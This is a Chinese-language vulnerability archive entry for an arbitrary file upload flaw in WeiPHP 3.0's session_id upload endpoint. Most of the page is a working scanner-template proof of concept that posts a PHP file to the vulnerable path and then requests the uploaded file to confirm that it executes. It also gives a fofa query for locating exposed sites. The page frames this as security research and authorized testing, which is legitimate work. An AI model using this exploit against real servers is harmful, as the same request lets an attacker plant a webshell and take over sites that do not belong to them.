---
title: 'weiphp3-sessionid-fileupload: WeiPHP3.0 session_id 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WeiPHP3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weiphp3-sessionid-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/QPI7Tdtt9J0PtCYuzSWy6JZgUdBP1JhNTdhLyxBPDDNHCyxYS6fk1S3ndscpFvWqCv8GCZUYHhzZNJctTOLExx3NEJCGwYSHqoYZw_NbXcYWS0EFDLCpweMwowKXPkLu
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/WeiPHP3.0-session_id-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1557084.html
- https://github.com/Threekiii/Awesome-POC
- https://github.com/RuoJi6/ruoji_scan_poc/blob/main/scan.py
---

# weiphp3-sessionid-fileupload: WeiPHP3.0 session_id 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QPI7Tdtt9J0PtCYuzSWy6JZgUdBP1JhNTdhLyxBPDDNHCyxYS6fk1S3ndscpFvWqCv8GCZUYHhzZNJctTOLExx3NEJCGwYSHqoYZw_NbXcYWS0EFDLCpweMwowKXPkLu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WeiPHP3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WeiPHP3.0 session_id 存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件。漏洞影响：WeiPHP3.0fofa-query: app="weiphp"

## PoC

```yaml
id: weiphp3-sessionid-fileupload

info:
  name: WeiPHP3.0 session_id 任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    WeiPHP3.0 session_id 存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件。漏洞影响：WeiPHP3.0
    fofa-query: app="weiphp"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/WeiPHP3.0%20session_id%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md

set:
    randstr: randomLowercase(4)
    md5str: md5(randstr)
    file: year(0) + "-" + month(0) + "-" + day(0) 
    rboundary: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /index.php?s=/Home/File/upload/session_id/scevs8hub3m5ogla05a421hb42.html
      headers:
        Content-Type: multipart/form-data; boundary=------------------------WebKitFormBoundary{{rboundary}}
      body: "\
        --------------------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"download\"; filename=\"882176.php\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        <?php\r\n\
        print(\"{{md5str}}\");\r\n\
        \r\n\
        --------------------------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"status":1')
    output:
      search: '"\"savename\":\"(?P<phpname>.+?).php".bsubmatch(response.body)'
      phpname: search["phpname"]
  r1:
    request:
      method: GET
      path: /Uploads/Download/{{file}}/{{phpname}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_weiphp3-sessionid-fileupload-weiphp3-0-session-id-任意文件上传漏洞.yaml`](../../pocs/2025/2025_weiphp3-sessionid-fileupload-weiphp3-0-session-id-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weiphp3-sessionid-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/WeiPHP3.0-session_id-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1557084.html
- https://github.com/Threekiii/Awesome-POC
- https://github.com/RuoJi6/ruoji_scan_poc/blob/main/scan.py
